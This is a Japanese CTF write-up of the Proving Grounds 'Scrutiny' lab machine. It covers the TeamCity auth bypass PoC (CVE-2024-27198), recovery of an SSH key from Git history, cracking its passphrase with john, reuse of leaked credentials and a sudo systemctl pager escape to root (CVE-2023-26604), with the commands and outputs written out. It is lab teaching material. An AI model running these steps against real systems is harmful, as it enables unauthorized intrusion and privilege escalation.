+++
title = "Proving Grounds Practice - Scrutiny Writeup"
date = "2026-12-01"
description = "TeamCity 2023.05.4のCVE-2024-27198（認証バイパス）を利用して初期アクセスを取得し、Gitコミット履歴に残っていた秘密鍵の解析とメール・隠しファイルからの資格情報の芋づる式漏洩を経て、systemd (CVE-2023-26604) によるsudo権限昇格でrootを取得"
tags = ["Proving Grounds Practice", "CTF", "[Linux]", "[Scrutiny]", "[TeamCity]", "[CVE-2024-27198]", "[CVE-2023-26604]", "[Credential Reuse]", "[Git History Leak]", "[Privilege Escalation]", "[medium]"]
categories = ["Proving Grounds Practice"]
toc = true
draft = false
+++

## Machine Info

| Field     | Details                  |
| --------- | ------------------------ |
| Machine   | Scrutiny                 |
| OS        | Linux (Ubuntu 20.04.6)   |
| Hostname  | onlyrands.com             |
| Target IP | \<RHOST\>                 |

---

## Reconnaissance

### Nmap Scan

まず対象ホストに対してSYNスキャンとバージョン検出を実施した。

```bash
sudo nmap -sS -sV -n -Pn <RHOST>
```

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
25/tcp open  smtp    Postfix smtpd
80/tcp open  http    nginx 1.18.0 (Ubuntu)
Service Info: Host: onlyrands.com; OS: Linux
```

ポート80でホスト名 `onlyrands.com` が確認できたため、`/etc/hosts` にエントリを追加する。

```bash
echo "<RHOST>  teams.onlyrands.com onlyrands.com" | sudo tee -a /etc/hosts
```

### Web Enumeration

ブラウザで `onlyrands.com` にアクセスすると企業サイトが表示され、右上のメニューから `teams.onlyrands.com` のログインページへ遷移した。これは **TeamCity** のログイン画面であり、フォーム下部に `Version 2023.05.4` と表示されていた。

---

## Exploitation

### CVE-2024-27198 - TeamCity Authentication Bypass

TeamCity 2023.05.4 を対象としたCVEを調査したところ、JetBrainsの公式アドバイザリで複数の脆弱性（CVE-2024-27198, CVE-2024-27199など）が公開されていることを確認した。このうち **CVE-2024-27198** は、認証を回避してTeamCity上に新規管理者ユーザーを作成できる脆弱性である。

公開PoCを使用した（通常は8111番ポートを狙うが、本環境ではリバースプロキシ経由で80番ポートがそのまま8111に転送されているため、ポート指定は不要）。

```bash
python3 CVE-2024-27198.py -t http://teams.onlyrands.com -u admin -p password
```

```text
[+] Version Found:  2023.05.4 (build 129421)
[+] Server vulnerable, returning HTTP 200
[+] New user test created succesfully!
```

作成されたユーザーでTeamCity管理画面にログインできた。

---

## Post-exploitation Enumeration

### Pending Build Queueからの手がかり

管理画面のビルドキューを確認したところ、Marco Tillman のビルド設定だけ他のユーザーよりビルド番号が1つ多いことに気づいた。Pending Changes を辿ると `Oops` というコミットメッセージが見つかり、サインオフアドレスは `marcot@onlyrands.com`。

### 誤ってコミットされたSSH秘密鍵

該当コミットの diff を確認すると、`id_rsa` ファイルが削除される形でコミットされていた（＝一度追加され、誤りに気づいて削除された形跡）。diffの `-` 行（削除行）が元の秘密鍵の内容そのものであるため、行頭の `-` を取り除いてローカルに保存した。

### 秘密鍵のパスフレーズ解析

```bash
ssh2john ./marco-id_rsa > marco-id_rsa.hash
john marco-id_rsa.hash -w:/usr/share/wordlists/rockyou.txt
```

```text
cheer            (marco-id_rsa)
```

結果の再確認は以下でも可能：

```bash
john --show marco-id_rsa.hash
```

取得したパスフレーズでSSHログインに成功し、`marcot` としてシェルを取得した。

---

## Lateral Movement

### ユーザー・グループの列挙

```bash
id
getent passwd
getent group
```

`marcot` は `freelancers` グループに所属しており、TeamCityを実行していると思われる `git` ユーザーの存在を確認した。

### `/srv/git` へのACL確認とlocal flag

```bash
getfacl /srv/git
```

`freelancers` グループに `r-x` 権限が付与されており、`/srv/git/local.txt` が読み取り可能であることを確認した。

### メールからの資格情報漏洩

ログイン時のMOTDに `You have mail.` と表示されていたため確認した。

```bash
mail
```

退職済みの元従業員 `matthewa` から残されたメールに、彼自身のアカウント認証情報と「parting gift（退職の置き土産）」についての記述があった。

### `matthewa` への切り替えと隠しファイル

```bash
su - matthewa
ls -la
```

一見バックアップファイルのように見える隠しファイル `.~` が見つかった（`ls` のデフォルト表示では見えず、`-a` で初めて表示される）。

```bash
cat .~
```

```text
Dach's password is "RefriedScabbedWasting502". I saw it once when he had to use my terminal to check TeamCity's status.
```

`getent passwd` のGECOSフィールド（`Brian Dach`）から、`Dach` = ユーザー `briand` であると特定した。

### `briand` への切り替え

```bash
su - briand
```

---

## Privilege Escalation

### sudo権限の確認

```bash
sudo -l
```

```text
User briand may run the following commands on onlyrands:
    (root) NOPASSWD: /usr/bin/systemctl status teamcity-server.service
```

### CVE-2023-26604 (systemd / less pager shell escape)

```bash
systemd --version
```

```text
systemd 245 (245.4-4ubuntu3.23)
```

systemd 247未満では `LESSSECURE` が設定されず、`systemctl status` の出力が `less` ページャーに渡される際、出力がターミナルの行数を超えるとページャー内から `!bash` でシェルを呼び出せる（CVE-2023-26604）。

```bash
sudo /usr/bin/systemctl status teamcity-server.service
```

CGroup情報を含む出力が端末の表示行数を超え、`less` ページャーが起動した状態で以下を入力する。

```text
!bash
```

root権限のシェルが起動した。

```bash
whoami
```

```text
root
```

---

## Root Flag

```bash
cd ~
ls
cat proof.txt
```

```text
6c5bfe80bd862d8402c81afe6cde74d2
```

---

## Summary

今回の **Scrutiny** では、TeamCity 2023.05.4に存在する **CVE-2024-27198**（認証バイパス）を利用して管理コンソールへの不正ログインを行い、Gitコミット履歴に残っていた誤って削除された秘密鍵を発見・解析して初期アクセス（`marcot`）を取得した。

その後、メールに残された退職者のアカウント情報、さらにそのアカウントのホームディレクトリに隠されていたメモファイルから次々と資格情報が芋づる式に漏洩しており、最終的に `briand`（administrationグループ）まで横移動した。`briand` に許可された限定的なsudo権限（`systemctl status`）は、**CVE-2023-26604** によるpagerシェルエスケープを悪用することでroot権限奪取につながった。

攻略の流れは以下のとおり。

1. Nmapによるポート・サービスの列挙
2. サブドメイン発見とTeamCity 2023.05.4の特定
3. CVE-2024-27198による認証バイパスで管理者ユーザーを作成
4. ビルドキューの異常から不審なコミット（`Oops`）を発見
5. Gitコミット履歴から誤って削除された秘密鍵を復元
6. john the ripperによる秘密鍵パスフレーズの解析（`cheer`）
7. SSHで`marcot`として初期アクセス
8. `/srv/git`へのACLからlocal flag取得
9. メールから退職者`matthewa`の資格情報を取得
10. 隠しファイル`.~`から`briand`の資格情報を取得
11. `sudo -l`で限定的な実行権限を確認
12. CVE-2023-26604を利用したless pagerシェルエスケープでroot権限取得

今回のポイントは、**単一の脆弱性（TeamCity）だけでなく、Gitの履歴に残る機密情報・メールでの平文パスワード共有・推測しやすい隠しファイルといった「運用上の人為的ミス」が連鎖的に悪用可能であったこと**、そして **「無害に見えるsudoコマンド」でも、pagerを経由したシェルエスケープにより権限昇格に直結しうること** である。
